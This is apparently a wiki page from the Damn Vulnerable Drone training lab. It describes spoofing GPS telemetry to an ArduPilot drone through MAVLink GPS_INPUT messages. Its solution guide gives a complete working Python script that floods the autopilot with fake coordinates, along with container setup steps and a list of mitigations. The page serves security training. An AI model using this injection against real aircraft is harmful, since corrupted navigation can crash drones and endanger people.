<i>Injecting false GPS data into the flight controller using MAVLink GPS_INPUT messages to override real positioning sources.</i>

[Damn Vulnerable Drone](/nicholasaleks/Damn-Vulnerable-Drone) > [Attack Scenarios](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Attack-Scenarios) > Injection > GPS Data Injection

# Description

GPS Data Injection involves spoofing GPS telemetry at the MAVLink layer using `GPS_INPUT` messages. Unlike traditional protocol tampering attacks that impersonate the GCS, this technique emulates a legitimate sensor — such as a second GPS unit — and injects trusted positional data directly into the drone’s state estimation system.

When ArduPilot is configured to allow MAVLink-based GPS (e.g., `GPS_TYPE2 = MAV`), the attacker can begin sending `GPS_INPUT` messages with a different `gps_id`. If their data appears higher quality (e.g., more satellites, lower HDOP), ArduPilot may blend or even switch to trusting the spoofed source — even mid-flight.

This type of injection is subtle, stealthy, and deeply trusted by the autopilot’s navigation stack.

# Resources

- <a href="https://mavlink.io/en/messages/common.html#GPS_INPUT">MAVLink GPS_INPUT</a>  
- <a href="https://ardupilot.org/copter/docs/common-optional-hardware-gps-blending.html">ArduPilot GPS Blending</a>  
- <a href="https://ardupilot.org/copter/docs/parameters.html#gps-type2-secondary-gps-type">ArduPilot Parameters: GPS_TYPE2</a>

---

<details>
<summary><strong>⚠️ Solution Guide</strong></summary>

<h3>Step 1. Launch an Attacker Container</h3>

<pre><code class="code mb-3 mt-3">docker run -it --rm --network=simulator --ip=10.13.0.99 --name gps_injector kalilinux/kali-rolling bash
</code></pre>

---

<h3>Step 2. Install Dependencies</h3>

<pre><code class="code mb-3 mt-3">apt update
apt install python3 python3-pip -y
pip3 install pymavlink
</code></pre>

---

<h3>Step 3. Create the Spoof Script</h3>

Create a file named `gps_injection.py` with the following contents:

<pre><code class="code mb-3 mt-3">from pymavlink import mavutil
import time

def inject_fake_gps():
    mav = mavutil.mavlink_connection('tcp:10.13.0.3:5760')
    mav.wait_heartbeat()
    print("[+] Connected to drone")

    while True:
        mav.mav.gps_input_send(
            time_usec=int(time.time() * 1e6),
            gps_id=1,  # Secondary GPS
            ignore_flags=0,
            time_week=0,
            time_week_ms=0,
            fix_type=3,
            lat=473566100,
            lon=854619300,
            alt=500,
            hdop=50,
            vdop=50,
            vn=0,
            ve=0,
            vd=0,
            speed_accuracy=0,
            horiz_accuracy=0,
            vert_accuracy=0,
            satellites_visible=10,
            yaw=0
        )
        print("[!] Spoofed GPS_INPUT sent (gps_id=1)")
        time.sleep(1)

if __name__ == "__main__":
    inject_fake_gps()
</code></pre>

---

<h3>Step 4. Run the Attack</h3>

<pre><code class="code mb-3 mt-3">python3 gps_injection.py
</code></pre>

This will begin sending a spoofed secondary GPS feed to the drone’s autopilot.

---

<h3>Step 5. Monitor the Impact</h3>

Open QGroundControl or MAVProxy and observe:

- Unexpected GPS coordinate shifts  
- Changes in altitude or heading  
- EKF inconsistencies  
- Failovers to GPS2 or GPS blending behavior

---

<h3>Comparison: Protocol Tampering vs GPS Data Injection</h3>

| Feature | Protocol Tampering | GPS Data Injection |
|--------|--------------------|---------------------|
| Source Spoofed | GCS | Sensor |
| Message Type | COMMAND_*, STATUSTEXT, SYS_STATUS | GPS_INPUT |
| Target Layer | Command/control | Sensor fusion / EKF |
| Trust Level | Moderate (based on sysid) | High (treated as real sensor) |
| Use Case | Force flight modes, spoof errors | Stealthily corrupt navigation |

---

<h3>Mitigation</h3>

- Enable <code>MAVLink2 signing</code>  
- Limit use of MAV-based sensors (set <code>GPS_TYPE2 = None</code> if unused)  
- Reject unsolicited GPS_INPUT from unknown system IDs  
- Use EKF masking and health filters to monitor input divergence

</details>
